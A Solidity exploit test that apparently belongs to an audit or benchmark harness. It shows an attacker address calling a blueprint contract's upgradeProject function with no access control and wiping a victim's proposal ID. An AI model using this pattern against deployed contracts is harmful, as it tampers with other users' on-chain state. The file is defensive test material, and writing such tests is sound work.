// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        (, bytes32 propBefore, ) = blueprint.getProjectInfo(pid);
        assertEq(propBefore, reqId, "proposal not set");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("upgradeProjectNoAccessControl", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 propAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(propAfter, bytes32(0), "requestProposalID not reset");
    }
}
